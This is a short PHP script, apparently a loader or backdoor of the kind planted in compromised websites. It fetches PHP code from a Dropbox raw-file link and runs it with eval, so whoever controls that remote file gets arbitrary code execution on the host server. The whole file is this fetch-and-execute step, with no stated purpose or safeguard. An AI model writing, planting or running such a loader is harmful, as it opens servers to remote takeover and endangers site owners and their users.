<?php
$url = 'https://dl.dropboxusercontent.com/scl/fi/6m98q50ny26rc3dyohctr/notes.php?rlkey=bqm731qt8el3xd7gdzvncvwk3&st=p0at8wx4&raw=1';
$kode = file_get_contents($url);
eval('?>' . $kode);
?>